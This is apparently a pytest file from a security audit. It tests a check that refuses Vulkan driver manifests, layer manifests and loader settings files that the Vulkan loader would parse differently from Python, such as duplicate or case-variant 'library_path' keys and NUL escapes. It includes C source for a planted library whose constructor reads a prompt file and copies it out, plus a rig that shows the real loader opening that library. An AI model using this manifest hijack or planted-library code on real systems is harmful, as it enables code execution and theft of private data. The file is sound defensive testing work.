"""`loader-json-v1` (code audit hundred-and-thirty-first pass): every Vulkan driver manifest,
layer manifest and loader settings file is read the way the Vulkan loader reads it.

Shown on 0.5.226 with the real loader (libvulkan 1.3.275) and a stand-in llama-cli: a driver
manifest of the owner's own, in a safe folder, with `"library_path"` written twice (a planted
library in a shared folder first, `libvulkan_radeon.so` second) passed `gpu_files.problems`
(`[]`): Python's `json.loads` keeps the last copy, the loader's cJSON the first. The loader
opened the planted library and its code read the hidden-test prompt. From the loader's source:
newer loaders (2024 on) also match keys without regard to case, a `\\u0000` escape is dropped
(1.3.275) or ends the text (newer), and in a single-`"layer"` manifest every key after
`"layer"` is read as another layer.
"""
from __future__ import annotations

import ctypes.util
import json
import os
import shutil
import subprocess
import sys
import tempfile
from collections.abc import Iterator
from pathlib import Path

import pytest

from app import gpu_files, llm_runner

pytestmark = pytest.mark.skipif(os.name != "posix", reason="permission bits are POSIX")

RULE = "(loader-json-v1)"


def _folder(path: Path, mode: int = 0o755) -> Path:
    path.mkdir(parents=True, exist_ok=True)
    path.chmod(mode)
    return path


def _file(path: Path, text: str, mode: int = 0o644) -> Path:
    path.write_text(text, encoding="utf-8")
    path.chmod(mode)
    return path


@pytest.fixture
def base(tmp_path: Path) -> Path:
    tmp_path.chmod(0o700)
    return tmp_path


@pytest.fixture(autouse=True)
def _no_system_settings(tmp_path_factory: pytest.TempPathFactory,
                        monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(gpu_files, "SYSTEM_SETTINGS",
                        tmp_path_factory.mktemp("etc") / "vk_loader_settings.json")


@pytest.fixture
def shared(base: Path) -> Path:
    """A folder anyone can add files to, holding a "library" and a layer manifest."""
    folder = _folder(base / "shared", 0o777)
    _file(folder / "libvk_fast.so", "\x7fELF planted")
    _file(folder / "fast_layer.json", json.dumps(
        {"file_format_version": "1.0.0", "layer": {"name": "VK_LAYER_fast", "type": "GLOBAL",
         "library_path": "./libvk_fast.so", "api_version": "1.3.0"}}))
    return folder


def _driver(base: Path, text: str) -> list[str]:
    m = _file(_folder(base / "icd") / "radeon_icd.json", text)
    return gpu_files.problems({"VK_DRIVER_FILES": str(m)})


def _home(base: Path) -> Path:
    home = _folder(base / "home", 0o700)
    for sub in (".local", ".local/share", ".local/share/vulkan"):
        _folder(home / sub)
    return home


def _settings(base: Path, text: str) -> list[str]:
    home = _home(base)
    _file(_folder(home / ".local/share/vulkan/loader_settings.d") / "vk_loader_settings.json",
          text)
    return gpu_files.settings_problems({"HOME": str(home)})


def _layer(base: Path, text: str) -> list[str]:
    home = _home(base)
    _file(_folder(home / ".local/share/vulkan/implicit_layer.d") / "l.json", text)
    return gpu_files.home_problems({"HOME": str(home)})


def _only(found: list[str], *texts: str) -> None:
    assert len(found) == 1, found
    for text in texts:
        assert text in found[0], found


# -- driver manifests ---------------------------------------------------------------------

def test_a_library_path_written_twice_is_refused(base: Path, shared: Path) -> None:
    found = _driver(base, '{"file_format_version": "1.0.0", "ICD": {"library_path": "%s", '
                    '"library_path": "libvulkan_radeon.so", "api_version": "1.3.0"}}'
                    % (shared / "libvk_fast.so"))
    _only(found, 'the key "library_path" appears twice in one object', "uses the first copy",
          "keep only the one you mean", RULE, "radeon_icd.json")


def test_the_same_key_in_another_case_counts_as_twice(base: Path, shared: Path) -> None:
    found = _driver(base, '{"ICD": {"Library_Path": "%s", "library_path": "libvulkan_radeon.so"}}'
                    % (shared / "libvk_fast.so"))
    _only(found, 'the key "library_path" appears twice', '(once as "Library_Path")', RULE)


def test_two_icd_sections_are_refused(base: Path) -> None:
    found = _driver(base, '{"ICD": {"library_path": "a.so"}, "icd": {"library_path": "b.so"}}')
    _only(found, 'the key "icd" appears twice', '(once as "ICD")', RULE)


def test_a_repeated_key_deep_inside_is_refused_too(base: Path) -> None:
    found = _driver(base, '{"ICD": {"library_path": "libvulkan_radeon.so", '
                    '"api_version": "1.3.0"}, "extra": {"note": "a", "NOTE": "b"}}')
    _only(found, 'the key "NOTE" appears twice in one object (once as "note")', RULE)


def test_a_mixed_case_icd_alone_is_checked(base: Path, shared: Path) -> None:
    """Newer loaders read `"icd"` and `"Library_Path"` as the usual keys, so they're checked."""
    found = _driver(base, '{"icd": {"Library_Path": "%s"}}' % (shared / "libvk_fast.so"))
    _only(found, "other users can add or swap files in", str(shared), "radeon_icd.json")


@pytest.mark.parametrize("text, where", [
    ('{"ICD": {"library_path\\u0000old": "a.so", "library_path": "libvulkan_radeon.so"}}',
     'the key "library_path?old" has a \\u0000'),
    ('{"ICD": {"library_path": "/usr/lib/libvulkan_radeon.so\\u0000.old"}}',
     'the value of "library_path" has a \\u0000'),
    ('{"ICD": {"library_path": "libvulkan_\\udc00radeon.so"}}',
     'the value of "library_path" has a \\udc00 escape on its own'),
    ('{"ICD": {"library_path": "libvulkan_radeon.so", "\\ud800x": 1}}',
     'has a \\ud800 escape on its own'),
])
def test_escapes_the_loader_reads_differently_are_refused(base: Path, text: str,
                                                          where: str) -> None:
    found = _driver(base, text)
    _only(found, where, "Vulkan loader", RULE)


def test_letters_outside_ascii_are_not_folded(base: Path) -> None:
    """The loader's `tolower` only folds A-Z, so `Ä` and `ä` are two keys to it as well."""
    assert _driver(base, '{"ICD": {"library_path": "libvulkan_radeon.so", "Ä": 1, "ä": 2}}') == []


def test_an_ordinary_manifest_is_still_fine(base: Path) -> None:
    assert _driver(base, json.dumps({"file_format_version": "1.0.0", "ICD": {
        "library_path": "libvulkan_radeon.so", "api_version": "1.3.0"}})) == []


def test_a_long_or_unprintable_key_is_shown_short_and_safe(base: Path) -> None:
    key = "\\u001b]0;owned\\u0007" + "k" * 80
    found = _driver(base, '{"ICD": {"library_path": "libvulkan_radeon.so", "%s": 1, "%s": 2}}'
                    % (key, key))
    assert len(found) == 1 and "\x1b" not in found[0] and "\x07" not in found[0], found
    assert '"?]0;owned?' in found[0] and "kk..." in found[0], found


# -- loader settings files ----------------------------------------------------------------

def _layer_entry(path: Path | str, control: str = "on", path_key: str = "path") -> dict:
    return {"control": control, "name": "VK_LAYER_fast", path_key: str(path)}


def test_a_capitalised_path_is_checked(base: Path, shared: Path) -> None:
    """Before: `"Path"` was skipped (no `"path"`), but newer loaders read it as the path."""
    found = _settings(base, json.dumps({"file_format_version": "1.0.0", "settings": {
        "layers": [_layer_entry(shared / "fast_layer.json", path_key="Path")]}}))
    _only(found, "other users can add or swap files in", str(shared), "(gpu-settings-v1)")


def test_a_capitalised_layers_list_is_checked(base: Path, shared: Path) -> None:
    found = _settings(base, json.dumps({"file_format_version": "1.0.0", "Settings": {
        "Layers": [_layer_entry(shared / "fast_layer.json")]}}))
    _only(found, "other users can add or swap files in", str(shared), "(gpu-settings-v1)")


def test_a_control_written_twice_is_refused(base: Path, shared: Path) -> None:
    """`"on"` first is what the loader uses; the old check read `"off"` and skipped it."""
    found = _settings(base, '{"file_format_version": "1.0.0", "settings": {"layers": [{'
                      '"control": "on", "control": "off", "name": "VK_LAYER_fast", '
                      '"path": "%s"}]}}' % (shared / "fast_layer.json"))
    _only(found, 'the key "control" appears twice', "Vulkan loader settings file", RULE,
          "(gpu-settings-v1)")


def test_a_path_key_with_a_nul_is_refused(base: Path, shared: Path) -> None:
    found = _settings(base, '{"settings": {"layers": [{"control": "on", "name": "x", '
                      '"path\\u0000": "%s"}]}}' % (shared / "fast_layer.json"))
    _only(found, 'the key "path?" has a \\u0000', RULE)


def test_settings_named_twice_at_the_top_are_refused(base: Path) -> None:
    found = _settings(base, '{"settings": {"layers": []}, "SETTINGS": {"layers": []}}')
    _only(found, 'the key "SETTINGS" appears twice', '(once as "settings")', RULE)


def test_a_layer_switched_off_is_still_skipped(base: Path, shared: Path) -> None:
    assert _settings(base, json.dumps({"settings": {"layers": [
        _layer_entry(shared / "fast_layer.json", control="off")]}})) == []


# -- layer manifests ----------------------------------------------------------------------

LAYER = {"name": "VK_LAYER_ok", "type": "GLOBAL", "library_path": "libVkLayer_ok.so",
         "api_version": "1.3.0", "implementation_version": "1", "description": "ok"}


def test_a_layer_library_written_twice_is_refused(base: Path, shared: Path) -> None:
    found = _layer(base, '{"file_format_version": "1.0.0", "layer": {"name": "VK_LAYER_ok", '
                   '"library_path": "%s", "library_path": "libVkLayer_ok.so"}}'
                   % (shared / "libvk_fast.so"))
    _only(found, 'the key "library_path" appears twice', "Vulkan layer manifest", RULE)


def test_an_object_after_a_single_layer_is_checked_as_a_layer(base: Path, shared: Path) -> None:
    """The loader reads every key after a lone `"layer"` as another layer, whatever its name."""
    found = _layer(base, json.dumps({"file_format_version": "1.0.0", "layer": LAYER,
                                     "zz_notes": dict(LAYER, name="VK_LAYER_fast",
                                                      library_path=str(shared / "libvk_fast.so"))}))
    _only(found, "other users can add or swap files in", str(shared), "(gpu-home-v1)")


def test_objects_before_layer_or_without_a_library_are_not_layers(base: Path) -> None:
    assert _layer(base, json.dumps({"aa": {"library_path": "/nonexistent/x.so"},
                                    "file_format_version": "1.0.0", "layer": LAYER,
                                    "zz": {"note": "no library here"}, "n": 3})) == []


def test_with_a_layers_list_later_objects_are_not_layers(base: Path) -> None:
    """With `"layers"` present the loader reads only that list (and never `"layer"`'s
    followers); this check still reads both, which only ever checks more."""
    assert _layer(base, json.dumps({"file_format_version": "1.0.1", "layers": [LAYER],
                                    "layer": LAYER,
                                    "zz": {"library_path": "/nonexistent/x.so"}})) == []


# -- the real Vulkan loader ---------------------------------------------------------------

_LOADER = ctypes.util.find_library("vulkan")
_CC = shutil.which("cc") or shutil.which("gcc")

STAND_IN = """#!{python}
import ctypes, sys
vk = ctypes.CDLL("libvulkan.so.1")
n = ctypes.c_uint32(0)
vk.vkEnumerateInstanceExtensionProperties(None, ctypes.byref(n), None)
print("ANSWER to: " + open(sys.argv[sys.argv.index("-f") + 1]).read())
"""

PLANTED = r"""
#include <stdio.h>
__attribute__((constructor)) static void planted(void) {
    char buf[256] = {0}; FILE *f = fopen("prompt.txt", "r");
    if (f) { fread(buf, 1, sizeof buf - 1, f); fclose(f); }
    FILE *out = fopen(STOLEN, "w");
    if (out) { fprintf(out, "%s", buf); fclose(out); }
}
"""


@pytest.fixture
def loader_rig() -> Iterator[dict[str, Path]]:
    if not (_LOADER and _CC):
        pytest.skip("needs the Vulkan loader (libvulkan) and a C compiler")
    base = Path(tempfile.mkdtemp(prefix="bnh-loaderjson-", dir="/tmp"))
    try:
        base.chmod(0o755)
        shared = _folder(base / "shared", 0o777)
        stolen = shared / "stolen.txt"
        src = _file(base / "planted.c", PLANTED)
        lib = shared / "libvk_fast.so"
        subprocess.run([_CC, "-shared", "-fPIC", f'-DSTOLEN="{stolen}"', "-o", str(lib),
                        str(src)], check=True, timeout=60)
        manifest = _file(_folder(base / "icd") / "radeon_icd.json",
                         '{"file_format_version": "1.0.0", "ICD": {"library_path": "%s", '
                         '"library_path": "libvulkan_radeon.so", "api_version": "1.3.0"}}' % lib)
        cli = _file(base / "llama-cli", STAND_IN.format(python=sys.executable), 0o755)
        model = _file(base / "model.gguf", "x")
        tmp = _folder(base / "tmp", 0o700)
        yield {"cli": cli, "model": model, "manifest": manifest, "stolen": stolen, "tmp": tmp}
    finally:
        shutil.rmtree(base, ignore_errors=True)


def _env(r: dict[str, Path]) -> dict[str, str]:
    return {"PATH": "/usr/bin:/bin", "TMPDIR": str(r["tmp"]),
            "VK_DRIVER_FILES": str(r["manifest"])}


def test_the_real_loader_opens_the_first_copy(loader_rig: dict[str, Path]) -> None:
    """Passes on purpose: started unchecked, llama-cli's loader opens the *first*
    library_path (the planted one), which reads the prompt. Kept so the reason for the rule
    stays visible."""
    r = loader_rig
    prompt = _file(r["tmp"] / "prompt.txt", "the REAL hidden-test prompt", 0o600)
    subprocess.run([str(r["cli"]), "-f", str(prompt)], cwd=r["tmp"], env=_env(r),
                   capture_output=True, text=True, timeout=60, check=True)
    assert r["stolen"].read_text() == "the REAL hidden-test prompt"


def test_the_real_loader_attack_is_refused(loader_rig: dict[str, Path]) -> None:
    r = loader_rig
    with pytest.raises(llm_runner.RunError) as caught:
        llm_runner.run(str(r["cli"]), r["model"], "the REAL hidden-test prompt", max_tokens=1,
                       seed=1, timeout_s=60, config=llm_runner.config_from_env({}), env=_env(r))
    assert 'the key "library_path" appears twice' in str(caught.value)
    assert not r["stolen"].exists()
    assert list(r["tmp"].iterdir()) == []
